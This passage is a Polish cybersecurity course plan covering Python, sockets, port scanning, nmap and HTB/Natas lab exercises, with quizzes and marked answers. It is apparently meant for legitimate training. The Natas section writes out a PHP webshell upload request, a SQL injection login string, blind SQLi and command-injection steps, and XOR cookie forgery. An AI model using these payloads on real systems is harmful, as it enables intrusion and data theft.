# Tydzień 5: Python podstawy
pojęcia: zmienna i typ, lista, słownik, pętla for/while, warunek if, funkcja, moduł, plik (open/with), wyjątek try/except, argparse
film: Python dla początkujących (pełny kurs) | https://www.youtube.com/results?search_query=python+for+beginners+full+course+freecodecamp
projekt: Repo `narzedzia`: parser logów logowania (`log_parser.py`) z README i przykładowym wynikiem

## Pon: Zmienne, typy i przepływ programu
cel: Piszesz programy z wejściem, warunkami i pętlami.
### Blok 1
1. Przeczytaj [ATBS rozdział 1](https://automatetheboringstuff.com/2e/chapter1/) i przepisuj przykłady do `python3` zamiast tylko czytać.
2. Typy: `type(5)`, `type("5")`, `type(5.0)`, `int("5") + 1`, `"5" * 3`. Zapisz, co zaskoczyło.
3. Napisz `wiek.py`: pyta o imię i rok urodzenia (`input()`), wypisuje wiek. Co się stanie, gdy wpiszesz literę?
### Blok 2
1. [ATBS rozdział 2](https://automatetheboringstuff.com/2e/chapter2/): `if/elif/else`, `while`, `for`, `range`, `break`.
2. Napisz `zgadnij.py`: program losuje liczbę (`import random`, `random.randint(1, 100)`), Ty zgadujesz, a on podpowiada „więcej/mniej”.
3. Dodaj licznik prób i limit 7 prób. Dlaczego 7 wystarczy dla 100 liczb? (wyszukiwanie binarne — log₂100 ≈ 7)
### Źródła
- kurs: Automate the Boring Stuff (darmowa książka) | https://automatetheboringstuff.com
- ćwiczenie: Exercism — ścieżka Python (darmowa) | https://exercism.org/tracks/python
- docs: Python — oficjalny tutorial | https://docs.python.org/3/tutorial/
### Zapamiętaj
- `input()` zawsze zwraca tekst (str); liczby trzeba zamienić `int()`.
- Wcięcia w Pythonie są częścią składni.
- Wyszukiwanie binarne (dzielenie na pół) to ta sama idea co w blind SQL injection.
### Zanotuj
- Tabela typów (int, float, str, bool, list, dict) z przykładem.
- Kod `zgadnij.py`.
### Pytania
- zamknięte: Program robi `wiek = input()`, a potem `wiek + 1`. Użytkownik wpisał 20. Co się stanie?
  - Błąd `TypeError`, bo `input()` zwraca tekst *
  - Wynik 21, bo Python sam zamieni tekst na liczbę
  - Wynik "201", bo `+` sklei oba napisy
  - Błąd `ValueError`
  - wyjaśnienie: `input()` zawsze zwraca str. Trzeba napisać `int(wiek) + 1`. `ValueError` pojawia się dopiero, gdy `int()` dostanie np. literę.
  - po: Blok 1
- otwarte: Dlaczego 7 prób wystarczy, żeby zgadnąć liczbę od 1 do 100?
  - odpowiedź: Za każdym razem pytam o środek i odrzucam połowę możliwości: 100 → 50 → 25 → … → 1. log₂100 ≈ 7. Ten sam pomysł przyspiesza blind SQL injection.
  - po: Blok 2

## Wt: Listy, słowniki i funkcje
cel: Przechowujesz dane w listach i słownikach i dzielisz program na funkcje.
### Blok 1
1. [ATBS rozdział 3](https://automatetheboringstuff.com/2e/chapter3/) (funkcje) i [rozdział 4](https://automatetheboringstuff.com/2e/chapter4/) (listy). Przepisuj przykłady.
2. Ćwicz: `porty = [22, 80, 443]`, `porty.append(8080)`, `porty.sort()`, `for p in porty: print(p)`, `porty[0]`, `porty[-1]`, `porty[1:3]`.
### Blok 2
1. [ATBS rozdział 5](https://automatetheboringstuff.com/2e/chapter5/) (słowniki). `uslugi = {22: "ssh", 80: "http"}`, `uslugi.get(21, "nieznana")`, `for port, nazwa in uslugi.items():`.
2. Napisz funkcję `licz_slowa(tekst)`, która zwraca słownik słowo → liczba wystąpień. Przetestuj na akapicie tekstu.
3. To samo krócej: `from collections import Counter`, `Counter(tekst.split()).most_common(5)`.
4. Zrób 2 zadania z ścieżki Python na [Exercism](https://exercism.org/tracks/python).
### Źródła
- kurs: ATBS — rozdział 4 (listy) | https://automatetheboringstuff.com/2e/chapter4/
- kurs: ATBS — rozdział 5 (słowniki) | https://automatetheboringstuff.com/2e/chapter5/
- docs: collections.Counter | https://docs.python.org/3/library/collections.html#collections.Counter
### Zapamiętaj
- Lista = uporządkowana kolekcja (indeksy od 0), słownik = klucz → wartość (szybkie wyszukiwanie).
- Funkcja = nazwany kawałek kodu z wejściem (argumenty) i wyjściem (`return`).
- `Counter` to gotowy licznik wystąpień — przyda się przy logach.
### Zanotuj
- Operacje na listach i słownikach z przykładami.
### Pytania
- zamknięte: Słownik `uslugi = {22: "ssh"}`. Jak bezpiecznie odczytać port 21, którego w nim nie ma?
  - `uslugi.get(21, "nieznana")` *
  - `uslugi[21]`
  - `uslugi.find(21)`
  - `uslugi(21)`
  - wyjaśnienie: `[21]` rzuci `KeyError`. `.get()` zwróci wartość domyślną.
  - po: Blok 2
- zamknięte: Masz listę 10 000 adresów IP z logu. Czym najkrócej policzysz, które powtarzają się najczęściej?
  - `Counter(lista).most_common(10)` *
  - `sorted(lista)[:10]`
  - `set(lista)`
  - `len(lista)`
  - wyjaśnienie: `Counter` zlicza wystąpienia. `set` usuwa duplikaty, ale gubi liczbę powtórzeń.
  - po: Blok 2

## Śr: Projekt — parser logów logowania
cel: Piszesz narzędzie, które czyta log i wykrywa adresy IP próbujące zgadywać hasła.
### Blok 1
1. Przygotuj dane: na Kali `sudo journalctl -u ssh --no-pager > ssh.log` albo pobierz przykładowy `auth.log` (wyszukaj „sample auth.log failed password”).
2. Znajdź linie „Failed password”: `grep "Failed password" ssh.log | head`. Zobacz, gdzie w linii jest IP.
3. W Pythonie: `with open("ssh.log") as f: for linia in f:` i wypisuj tylko linie zawierające "Failed password".
### Blok 2
1. Wyciągnij IP wyrażeniem regularnym: `import re`, `m = re.search(r"from (\d+\.\d+\.\d+\.\d+)", linia)`, `m.group(1)`.
2. Zlicz IP przez `Counter` i wypisz 10 najczęstszych z liczbą prób.
3. Dodaj próg: oznacz `[!] możliwy brute force` dla IP z ponad 5 próbami.
4. Commit do repo `narzedzia` z README: co robi, jak uruchomić, przykładowy wynik.
### Źródła
- kurs: ATBS — rozdział 7 (wyrażenia regularne) | https://automatetheboringstuff.com/2e/chapter7/
- narzędzie: regex101 — tester wyrażeń regularnych | https://regex101.com
- kurs: ATBS — rozdział 9 (pliki) | https://automatetheboringstuff.com/2e/chapter9/
### Zapamiętaj
- `with open(...)` zamyka plik automatycznie.
- `\d+` = jedna lub więcej cyfr, `\.` = dosłowna kropka, `( )` = grupa do wyciągnięcia.
- Obrońca liczy nieudane logowania z jednego IP — atakujący musi o tym wiedzieć (limity, blokady).
### Zanotuj
- Wyrażenie regularne na IPv4 z wyjaśnieniem każdego elementu.
### Pytania
- zamknięte: Co dopasuje wyrażenie `\d+\.\d+\.\d+\.\d+`?
  - Cztery grupy cyfr rozdzielone kropkami, np. adres IPv4 *
  - Tylko poprawne adresy IPv4, z liczbami od 0 do 255
  - Dowolny tekst z kropkami
  - Cztery dowolne znaki
  - wyjaśnienie: `\d+` = jedna lub więcej cyfr, `\.` = kropka. Uwaga: pasuje też do 999.1.1.1, bo regex nie sprawdza zakresu.
  - po: Blok 2
- otwarte: Po czym w logu SSH poznasz, że ktoś zgaduje hasła?
  - odpowiedź: Wiele linii „Failed password” z jednego adresu IP w krótkim czasie, często dla różnych loginów. To samo zlicza obrońca: próg nieudanych prób na IP.

## Czw: Pliki, wyjątki i argumenty programu
cel: Twoje skrypty przyjmują argumenty z linii poleceń, obsługują błędy i działają na plikach.
### Blok 1
1. [ATBS rozdział 9](https://automatetheboringstuff.com/2e/chapter9/): `pathlib.Path`, czytanie i zapis plików, `Path.home()`, `.exists()`, `.glob("*.txt")`.
2. Wyjątki: `try: open("brak.txt") except FileNotFoundError: print("Nie ma pliku")`. Sprawdź, co się dzieje bez `try`.
### Blok 2
1. Dodaj `argparse` do parsera logów: `parser.add_argument("plik")`, `parser.add_argument("--prog", type=int, default=5)`.
2. Uruchom `python3 log_parser.py --help` — argparse sam generuje pomoc.
3. Dodaj opcję `--csv wynik.csv`, która zapisuje wynik do pliku CSV (`import csv`).
### Źródła
- docs: argparse — tutorial | https://docs.python.org/3/howto/argparse.html
- docs: pathlib | https://docs.python.org/3/library/pathlib.html
- kurs: ATBS — rozdział 10 (organizowanie plików) | https://automatetheboringstuff.com/2e/chapter10/
### Zapamiętaj
- argparse daje pomoc `--help`, typy i wartości domyślne za darmo.
- Łap konkretne wyjątki (`FileNotFoundError`), nie wszystkie naraz.
### Zanotuj
- Szablon skryptu z argparse, main() i `if __name__ == "__main__":`.
### Pytania
- zamknięte: Dlaczego lepiej pisać `except FileNotFoundError:` niż samo `except:`?
  - Samo `except:` ukrywa także błędy, których się nie spodziewasz *
  - Samo `except:` jest błędem składni w nowych wersjach Pythona
  - `FileNotFoundError` działa szybciej
  - Samo `except:` nie łapie braku pliku, tylko błędy sieci
  - wyjaśnienie: Łapiesz konkretny, spodziewany błąd. Reszta ma się głośno wywrócić, żebyś ją zobaczył(a).
  - po: Blok 1

## Sob: Python w zadaniach CTF
cel: Używasz Pythona do rozwiązywania zagadek i automatyzacji powtarzalnych prób.
### Blok 1
1. Na [picoGym](https://play.picoctf.org/practice) wyszukaj zadania „Python Wrangling”, „fixme1.py”, „fixme2.py”, „convertme.py” (General Skills). Rozwiąż 2.
2. Przy „fixme” najpierw przeczytaj komunikat błędu od dołu: typ błędu + numer linii.
### Blok 2
1. Seria „PW Crack 1–3” na picoGym: czytaj kod sprawdzający hasło i zrozum, jak go obejść.
2. W „PW Crack 3+” napisz pętlę, która sprawdza listę kandydatów automatycznie.
### Blok 3
1. Napisz `hash_check.py`: liczy MD5 i SHA256 podanego tekstu (`import hashlib`) i porównuje z hashem z argumentu.
2. Dodaj tryb słownikowy: czyta listę słów z pliku i szuka tego, którego hash pasuje. To uproszczony „John the Ripper”.
### Blok 4
1. Przejrzyj kod z tygodnia: nazwy zmiennych, funkcje, docstringi. Popraw 1 rzecz w każdym skrypcie.
2. Dopisz do README repo `narzedzia` listę narzędzi z jednym zdaniem opisu.
### Źródła
- ctf: picoGym — General Skills | https://play.picoctf.org/practice
- docs: hashlib | https://docs.python.org/3/library/hashlib.html
- film: John Hammond — rozwiązywanie zadań CTF w Pythonie | https://www.youtube.com/results?search_query=john+hammond+picoctf+python
### Zapamiętaj
- Traceback czytaj od dołu: tam jest typ błędu i miejsce.
- Łamanie hasła słownikiem = liczenie hashy kandydatów i porównywanie. Dlatego hasło z popularnej listy pada w sekundę.
### Zanotuj
- Kod `hash_check.py` i wnioski o długości/złożoności haseł.
### Pytania
- zamknięte: Program pythonowy kończy się długim błędem (traceback). Gdzie patrzysz najpierw?
  - Na ostatnią linię: typ błędu i opis *
  - Na pierwszą linię
  - Na import modułów
  - Na linię z `Traceback (most recent call last)`
  - wyjaśnienie: Na dole jest typ błędu i komunikat, tuż nad nim plik i numer linii.
  - po: Blok 2
- otwarte: Jak działa łamanie hasha słownikiem?
  - odpowiedź: Biorę kolejne słowa z listy, liczę hash każdego i porównuję z szukanym. Hasha się nie „odszyfrowuje” — zgaduje się hasło, które go daje.
  - po: Blok 3

# Tydzień 6: Python sieci
pojęcia: socket, klient i serwer TCP, bind/listen/accept, timeout, banner grabbing, wątki, ThreadPoolExecutor, requests, sesja HTTP, automatyzacja logowania
film: Python socket programming | https://www.youtube.com/results?search_query=python+socket+programming+tutorial
projekt: `port_scanner.py` (wielowątkowy, z banner grabbing) w repo `narzedzia` + writeup Natas 8–15 z automatyzacją w Pythonie

## Pon: Gniazda TCP — klient i serwer
cel: Piszesz serwer echo i klienta, rozumiesz bind, listen, accept, connect.
### Blok 1
1. Przeczytaj [Socket Programming HOWTO](https://docs.python.org/3/howto/sockets.html) — część o klientach i serwerach.
2. Serwer: `socket.socket(socket.AF_INET, socket.SOCK_STREAM)`, `bind(("127.0.0.1", 9000))`, `listen()`, `conn, addr = s.accept()`, `conn.sendall(conn.recv(1024))`.
3. Przetestuj serwer netcatem: `nc 127.0.0.1 9000`, wpisz tekst — wraca.
### Blok 2
1. Napisz klienta: `connect`, `sendall(b"czesc\n")`, `recv(1024)`. Pamiętaj: sockety wysyłają bajty (`b""`, `.encode()`, `.decode()`).
2. Dodaj `settimeout(2)` i obsłuż `socket.timeout` oraz `ConnectionRefusedError`.
3. Klient do prawdziwej usługi: połącz się z `scanme.nmap.org` na porcie 22 i odczytaj baner SSH.
### Źródła
- docs: Socket Programming HOWTO | https://docs.python.org/3/howto/sockets.html
- docs: moduł socket | https://docs.python.org/3/library/socket.html
- strona: scanme.nmap.org — host do legalnych testów | http://scanme.nmap.org
### Zapamiętaj
- Serwer: socket → bind → listen → accept. Klient: socket → connect.
- Sieć przenosi bajty: `encode()` przed wysłaniem, `decode()` po odbiorze.
- „Connection refused” = port zamknięty, timeout = filtrowany albo host nie odpowiada.
### Zanotuj
- Schemat klient–serwer z kolejnością wywołań.
### Pytania
- zamknięte: Jaka jest kolejność wywołań po stronie serwera TCP?
  - socket → bind → listen → accept *
  - socket → connect → listen → accept
  - bind → socket → accept → listen
  - socket → accept → bind → listen
  - wyjaśnienie: Serwer zajmuje adres (bind), zaczyna słuchać (listen) i przyjmuje połączenie (accept). `connect` robi klient.
  - po: Blok 1
- zamknięte: Twój klient dostaje `ConnectionRefusedError`. Co to mówi o porcie?
  - Jest zamknięty: host odpowiedział odmową *
  - Jest filtrowany: zapora po cichu odrzuca pakiety
  - Host jest wyłączony
  - Port jest otwarty, ale zajęty
  - wyjaśnienie: Odmowa = przyszedł RST. Przy filtrowaniu albo braku hosta zobaczysz timeout.
  - po: Blok 2

## Wt: HTTP i API z Pythona
cel: Rozmawiasz z API w JSON i automatyzujesz formularze logowania.
### Blok 1
1. Odpytaj publiczne API: `requests.get("https://api.github.com/users/torvalds").json()`. Wypisz 3 pola.
2. Uwierzytelnianie Basic: `requests.get("https://httpbin.org/basic-auth/user/pass", auth=("user", "pass")).status_code`. Sprawdź też złe hasło.
### Blok 2
1. Natas 8→9: zadanie wymaga odwrócenia funkcji kodującej (base64, odwrócenie, hex). Odwróć ją w Pythonie krok po kroku.
2. Natas 9→10: wstrzyknięcie komendy do `grep` przez formularz. Wyślij żądanie z Pythona: `requests.get(url, params={"needle": "...", "submit": "Search"}, auth=("natas9", HASLO))`.
3. Zapisz, dlaczego to podatność: dane użytkownika trafiły do komendy systemowej.
### Źródła
- ctf: OverTheWire Natas | https://overthewire.org/wargames/natas/
- docs: Requests — uwierzytelnianie | https://requests.readthedocs.io/en/latest/user/authentication/
- narzędzie: httpbin | https://httpbin.org
### Zapamiętaj
- `auth=(login, haslo)` = HTTP Basic Auth (Natas tak działa).
- Wstrzykiwanie komend (command injection) powstaje, gdy wejście użytkownika trafia do powłoki.
### Zanotuj
- Odwrócona funkcja z Natas 8 jako kod.
### Pytania
- zamknięte: Strona wkleja tekst z formularza do polecenia `grep … plik.txt`. Jak nazywa się ta podatność?
  - Command injection *
  - SQL injection
  - XSS
  - Path traversal
  - wyjaśnienie: Dane użytkownika trafiają do powłoki. Obrona: nie wywoływać powłoki, przekazywać argumenty jako listę.
  - po: Blok 2
- otwarte: Co robi `auth=("user", "pass")` w `requests` i czym jest Basic Auth?
  - odpowiedź: Dodaje nagłówek `Authorization: Basic` z loginem i hasłem zakodowanym w base64. To tylko kodowanie, nie szyfrowanie — bez HTTPS hasło widać w ruchu.
  - po: Blok 1

## Śr: Wielowątkowy skaner portów
cel: Piszesz skaner portów TCP z wątkami, timeoutem i odczytem banerów.
### Blok 1
1. Funkcja `skanuj(host, port)`: `connect_ex((host, port))` zwraca 0, gdy port jest otwarty. Ustaw timeout 0.5 s.
2. Pętla po portach 1–1024 na `scanme.nmap.org` (albo `127.0.0.1`). Zmierz czas `time.time()` — wolno, prawda?
3. Przyspiesz: `from concurrent.futures import ThreadPoolExecutor`, `with ThreadPoolExecutor(100) as ex: wyniki = ex.map(...)`.
### Blok 2
1. Banner grabbing: dla otwartych portów spróbuj `recv(1024)` i wypisz pierwszą linię.
2. argparse: `host`, `--porty 1-1024`, `--watki 100`. Parsuj zakres `a-b`.
3. Porównaj wynik z `nmap scanme.nmap.org`. Czego Twój skaner nie wykrywa? (UDP, wersje usług, porty filtrowane)
4. Commit z README i uwagą: „skanuj tylko hosty, na które masz zgodę”.
### Źródła
- docs: concurrent.futures | https://docs.python.org/3/library/concurrent.futures.html
- strona: scanme.nmap.org | http://scanme.nmap.org
- film: Skaner portów w Pythonie | https://www.youtube.com/results?search_query=python+port+scanner+threading
### Zapamiętaj
- `connect_ex` = pełny handshake TCP (jak `nmap -sT`), głośny w logach celu.
- Wątki przyspieszają zadania, które głównie czekają na sieć.
- Skanowanie bez zgody jest nielegalne — używaj scanme.nmap.org, swoich maszyn i labów.
### Zanotuj
- Kod skanera i porównanie wyników z nmapem.
### Pytania
- zamknięte: Co znaczy, że `s.connect_ex((host, 80))` zwróciło 0?
  - Port jest otwarty *
  - Port jest zamknięty
  - Upłynął limit czasu
  - Wysłano 0 bajtów
  - wyjaśnienie: `connect_ex` zwraca kod błędu, a 0 oznacza brak błędu, czyli udane połączenie.
  - po: Blok 1
- zamknięte: Dlaczego wątki tak bardzo przyspieszają skaner portów?
  - Skaner głównie czeka na odpowiedzi, a w tym czasie inne wątki mogą pytać *
  - Wątki zwiększają prędkość procesora, więc każde połączenie trwa krócej
  - Python wykonuje obliczenia na wielu rdzeniach naraz
  - Wątki omijają zaporę, bo każdy z nich ma inny adres IP
  - wyjaśnienie: To praca „czekająca na sieć” (I/O). Przy ciężkich obliczeniach wątki w Pythonie nie pomogą tak bardzo.
  - po: Blok 1

## Czw: Automatyzacja zadań webowych
cel: Piszesz skrypty, które za Ciebie wysyłają dziesiątki żądań i analizują odpowiedzi.
### Blok 1
1. Natas 10→11: to samo co 9, ale filtr blokuje `;` i `&`. Pomyśl, jak użyć samego `grep`, żeby odczytać inny plik.
2. Natas 11→12: ciasteczko zaszyfrowane XOR-em. Zrozum w kodzie PHP, że znając tekst jawny i szyfrogram, odzyskasz klucz.
### Blok 2
1. Napisz w Pythonie odzyskanie klucza XOR: `bytes(a ^ b for a, b in zip(jawny, szyfr))`.
2. Wygeneruj nowe ciasteczko z `showpassword=yes` i wyślij je przez `requests` (`cookies={"data": ...}`).
3. Zapisz lekcję: szyfrowanie bez integralności (XOR, brak podpisu) pozwala podrabiać dane.
### Źródła
- ctf: OverTheWire Natas | https://overthewire.org/wargames/natas/
- docs: Operator XOR w Pythonie | https://docs.python.org/3/reference/expressions.html#binary-bitwise-operations
- narzędzie: CyberChef (XOR, base64) | https://gchq.github.io/CyberChef/
### Zapamiętaj
- A ⊕ K = C, więc A ⊕ C = K: znając tekst jawny i szyfrogram, masz klucz.
- Ciasteczko bez podpisu to ciasteczko, które użytkownik może zmienić.
### Zanotuj
- Rozwiązanie Natas 11 krok po kroku jako skrypt.
### Pytania
- zamknięte: Znasz tekst jawny ciasteczka i jego wersję zaszyfrowaną XOR-em. Co możesz policzyć?
  - Klucz: tekst jawny XOR szyfrogram *
  - Nic, dopóki nie zdobędziesz klucza
  - Tylko długość klucza
  - Hash klucza
  - wyjaśnienie: A ⊕ K = C, więc A ⊕ C = K. Z kluczem podrobisz dowolne ciasteczko.
  - po: Blok 2
- otwarte: Czego brakuje ciasteczku, które jest zaszyfrowane, ale da się je podrobić?
  - odpowiedź: Integralności, czyli podpisu (np. HMAC). Szyfrowanie ukrywa treść, ale nie dowodzi, że nikt jej nie zmienił.

## Sob: Natas — upload i wstrzyknięcia
cel: Łączysz HTTP, Pythona i myślenie atakującego w dłuższych zadaniach.
### Blok 1
1. Natas 12→13: upload pliku. Strona zmienia rozszerzenie na `.jpg` po stronie klienta. Przechwyć żądanie (DevTools albo Python) i wyślij plik `.php`.
2. Kod: `requests.post(url, files={"uploadedfile": ("a.php", "<?php system($_GET['c']); ?>")}, data={"filename": "a.php"}, auth=...)`.
### Blok 2
1. Natas 13→14: serwer sprawdza nagłówek pliku (magic bytes). Dodaj na początek `GIF89a` albo bajty JPEG.
2. Zapisz, czym jest webshell i dlaczego upload to krytyczna podatność.
### Blok 3
1. Natas 14→15: SQL injection w logowaniu. Spróbuj login `" or 1=1 -- -`. Przeczytaj zapytanie w kodzie i zrozum, dlaczego działa.
2. Natas 15→16: blind SQLi — strona odpowiada tylko „istnieje / nie istnieje”. Napisz skrypt, który zgaduje hasło znak po znaku (`LIKE BINARY "a%"`).
### Blok 4
1. Dokończ skrypt z bloku 3 (to ten sam pomysł co wyszukiwanie binarne z tygodnia 5).
2. Writeup Natas 8–15: wspólny wzór — dane od użytkownika trafiały gdzieś bez kontroli (powłoka, plik, SQL).
### Źródła
- ctf: OverTheWire Natas | https://overthewire.org/wargames/natas/
- docs: Requests — wysyłanie plików | https://requests.readthedocs.io/en/latest/user/quickstart/#post-a-multipart-encoded-file
- film: Natas walkthrough (po samodzielnej próbie) | https://www.youtube.com/results?search_query=overthewire+natas+12+13+14+15
### Zapamiętaj
- Walidacja po stronie klienta (JS, rozszerzenie w formularzu) nie chroni serwera.
- Blind SQLi = zadawanie tysięcy pytań tak/nie. Bez skryptu ani rusz.
### Zanotuj
- Skrypt do blind SQLi z Natas 15 z komentarzami.
### Pytania
- zamknięte: Strona sprawdza rozszerzenie pliku tylko w JavaScripcie. Jak wgrasz `.php`?
  - Wyślę żądanie poza przeglądarką albo zmienię je po drodze *
  - Zmienię nazwę pliku na `.jpg.`
  - Nie da się, bo serwer też zobaczy złe rozszerzenie
  - Wyłączę HTTPS
  - wyjaśnienie: Kod w przeglądarce mogę pominąć (Python, curl, Burp). Kontrola musi być na serwerze.
  - po: Blok 1
- zamknięte: Strona odpowiada tylko „użytkownik istnieje” albo „nie istnieje”. Czy da się wyciągnąć hasło z bazy?
  - Tak, zgadując znak po znaku pytaniami tak/nie *
  - Nie, bo strona nie pokazuje danych
  - Tak, ale tylko z hasłem administratora
  - Nie, do tego potrzebny jest błąd SQL na ekranie
  - wyjaśnienie: To blind SQL injection. Każda odpowiedź to 1 bit informacji, więc potrzebny jest skrypt.
  - po: Blok 3

# Tydzień 7: nmap i Bash
pojęcia: host discovery, skan SYN vs connect, UDP, -sV, -sC, NSE, -p-, -oA, timing -T, enumeracja usług, FTP anonymous, SMB, gobuster/ffuf
film: NetworkChuck / HackerSploit — nmap tutorial | https://www.youtube.com/results?search_query=nmap+tutorial+for+beginners+hackersploit
projekt: Ściąga nmap (`20-Sciagi/nmap.md`) + skrypt `recon.sh` w repo + writeup maszyn Starting Point Tier 0

## Pon: Podstawy nmap
cel: Skanujesz host, rozumiesz typy skanów i zapisujesz wyniki w formacie do dalszej pracy.
### Blok 1
1. Przeczytaj w [Nmap Reference Guide](https://nmap.org/book/man.html) sekcje „Host Discovery” i „Port Scanning Techniques”.
2. Skanuj legalny cel: `nmap scanme.nmap.org` (domyślnie 1000 najpopularniejszych portów).
3. Porównaj: `sudo nmap -sS` (SYN, „półotwarty”) i `nmap -sT` (pełne połączenie). Który zostawia mniej śladów i dlaczego potrzebuje root?
### Blok 2
1. Wersje i skrypty: `nmap -sV -sC -oA scanme scanme.nmap.org`. Otwórz pliki `.nmap`, `.gnmap`, `.xml`.
2. Wszystkie porty: `nmap -p- --min-rate 1000 scanme.nmap.org` (wolniej, ale nic nie umknie).
3. UDP: `sudo nmap -sU --top-ports 20 scanme.nmap.org`. Dlaczego UDP jest wolne i niepewne?
4. Stany portów: open, closed, filtered — zapisz, co oznacza każdy.
### Źródła
- docs: Nmap Reference Guide | https://nmap.org/book/man.html
- książka: Nmap Network Scanning (darmowe rozdziały) | https://nmap.org/book/
- lab: TryHackMe — Further Nmap | https://tryhackme.com/room/furthernmap
### Zapamiętaj
- Standard na maszynach CTF: najpierw `-p-` szybko, potem `-sC -sV` tylko na otwartych portach.
- `-oA nazwa` zapisuje 3 formaty naraz, więc nie musisz skanować drugi raz.
- `filtered` = firewall nie odpowiada, `closed` = host odpowiada RST.
### Zanotuj
- Ściąga nmap: 10 przełączników z opisem.
### Pytania
- komenda: Przeskanuj wszystkie porty TCP hosta `10.10.10.5`, wysyłając co najmniej 1000 pakietów na sekundę.
  - odpowiedź: nmap -p- --min-rate 1000 10.10.10.5
  - akceptuj: nmap --min-rate 1000 -p- 10.10.10.5 || nmap --min-rate=1000 -p- 10.10.10.5 || nmap -p- --min-rate=1000 10.10.10.5 || sudo nmap -p- --min-rate 1000 10.10.10.5 || nmap -p- 10.10.10.5 --min-rate 1000
  - wyjaśnienie: `-p-` = porty 1–65535. Domyślnie nmap sprawdza tylko 1000 najpopularniejszych.
  - po: Blok 2
- zamknięte: nmap pokazuje port jako `filtered`. Co to znaczy?
  - Coś (zwykle zapora) połyka pakiety i nmap nie wie, czy port jest otwarty *
  - Host odpowiedział pakietem RST, więc na porcie nic nie nasłuchuje
  - Port jest otwarty, ale usługa wymaga hasła przed podaniem wersji
  - Port obsługuje tylko UDP
  - wyjaśnienie: RST oznacza `closed`. Brak odpowiedzi albo ICMP „administratively prohibited” to `filtered`.
  - po: Blok 2
- otwarte: Czym różni się skan SYN (`-sS`) od pełnego połączenia (`-sT`)?
  - odpowiedź: `-sS` wysyła SYN i po SYN/ACK zrywa — nie kończy handshake, jest szybszy, ale wymaga roota (surowe pakiety). `-sT` zestawia pełne połączenie, działa bez roota i zostawia wpis w logach usługi.
  - po: Blok 1

## Wt: Skrypty NSE i interpretacja wyników
cel: Używasz skryptów NSE i wyciągasz z wyniku skanu plan dalszego ataku.
### Blok 1
1. Przejdź zadania w pokoju [Further Nmap](https://tryhackme.com/room/furthernmap) o NSE i opcjach wyjścia.
2. Lista skryptów: `ls /usr/share/nmap/scripts | grep smb`. Pomoc do skryptu: `nmap --script-help http-title`.
### Blok 2
1. Uruchom kategorie: `nmap --script "default and safe" scanme.nmap.org`. Nie używaj kategorii `exploit`/`dos` na celach bez zgody.
2. Przeczytaj wynik `-sC -sV` z poniedziałku i dla każdego portu wpisz w notatce: usługa, wersja, „co mogę sprawdzić dalej”.
3. Wyszukaj wersję usługi: `searchsploit openssh 6.6` (Kali). Zrozum: znaleziony exploit to trop, nie gwarancja.
### Źródła
- docs: NSE — dokumentacja skryptów | https://nmap.org/nsedoc/
- lab: TryHackMe — Further Nmap | https://tryhackme.com/room/furthernmap
- narzędzie: Exploit-DB / searchsploit | https://www.exploit-db.com/searchsploit
### Zapamiętaj
- Wynik skanu to lista pytań: każda usługa i wersja to kierunek do sprawdzenia.
- `searchsploit` szuka exploitów lokalnie w kopii Exploit-DB.
### Zanotuj
- Szablon „port → usługa → wersja → co dalej”.
### Pytania
- komenda: Wyszukaj w lokalnej kopii Exploit-DB exploity na `openssh 6.6`.
  - odpowiedź: searchsploit openssh 6.6
  - akceptuj: searchsploit "openssh 6.6"
  - wyjaśnienie: To trop, nie gwarancja: sprawdź wersję, warunki i czy cel jest naprawdę podatny.
  - po: Blok 2
- zamknięte: Skan pokazał `Apache 2.4.49`. Jaki jest następny krok?
  - Sprawdzić znane podatności tej wersji i stronę, którą serwuje *
  - Od razu uruchomić wszystkie skrypty z kategorii `exploit`
  - Pominąć, bo WWW to nie infrastruktura
  - Przeskanować jeszcze raz wolniej
  - wyjaśnienie: Wersja to kierunek. Apache 2.4.49 ma znaną lukę path traversal (CVE-2021-41773).

## Śr: Skrypt recon.sh
cel: Automatyzujesz pierwszy etap pracy z maszyną: katalogi, skany, podsumowanie.
### Blok 1
1. Skrypt `recon.sh IP NAZWA`: tworzy `~/ctf/NAZWA/{nmap,loot,exploit}` i plik `notatki.md` z szablonem.
2. Krok 1 skanu: `nmap -p- --min-rate 1000 -oG nmap/all.gnmap IP`.
3. Wyciągnij porty: `grep -oP '\d+/open' nmap/all.gnmap | cut -d/ -f1 | paste -sd,`.
### Blok 2
1. Krok 2: `nmap -sC -sV -p PORTY -oA nmap/detal IP`.
2. Jeśli otwarty port 80/443: dodaj na końcu podpowiedź „uruchom gobuster/ffuf”.
3. Wypisz podsumowanie kolorami i czas trwania.
4. Commit do repo `narzedzia`. Od teraz używasz tego skryptu na każdej maszynie.
### Źródła
- narzędzie: ShellCheck | https://www.shellcheck.net
- docs: Bash Reference Manual | https://www.gnu.org/software/bash/manual/bash.html
- film: Automatyzacja rekonesansu w Bashu | https://www.youtube.com/results?search_query=bash+script+nmap+automation+recon
### Zapamiętaj
- Powtarzalna struktura katalogów = szybsze writeupy i mniej zgubionych danych.
- `grep -oP` z regexem wyciąga dokładnie te fragmenty, których potrzebujesz.
### Zanotuj
- Kod `recon.sh` i przykładowe uruchomienie.
### Pytania
- otwarte: Dlaczego `recon.sh` skanuje w dwóch krokach (najpierw `-p-`, potem `-sC -sV`)?
  - odpowiedź: Pierwszy skan szybko znajduje otwarte porty, drugi (wolny i dokładny) sprawdza tylko je. Uruchomienie `-sC -sV` na wszystkich 65 535 portach trwałoby bardzo długo.
  - po: Blok 1

## Czw: Enumeracja usług — Starting Point
cel: Przechodzisz pierwsze maszyny HTB Starting Point, enumerując Telnet, FTP i SMB.
### Blok 1
1. HTB → Starting Point → Tier 0. Pobierz konfigurację VPN i połącz się: `sudo openvpn plik.ovpn`. Sprawdź `ip a` (interfejs `tun0`).
2. Maszyna **Meow**: skan, port 23 (Telnet), logowanie jako `root` bez hasła. Odpowiedz na pytania zadania.
### Blok 2
1. Maszyna **Fawn**: FTP z dostępem anonimowym. `ftp IP`, login `anonymous`, `ls`, `get flag.txt`.
2. Maszyna **Dancing**: SMB. `smbclient -L //IP -N` (lista udziałów bez hasła), potem `smbclient //IP/UDZIAL -N`.
3. Wniosek z trzech maszyn: najczęstszy błąd to usługa bez hasła albo z dostępem anonimowym.
### Źródła
- lab: HTB Starting Point (darmowy Tier 0) | https://app.hackthebox.com/starting-point
- docs: HackTricks — Pentesting FTP | https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-ftp/index.html
- docs: HackTricks — Pentesting SMB | https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-smb/index.html
### Zapamiętaj
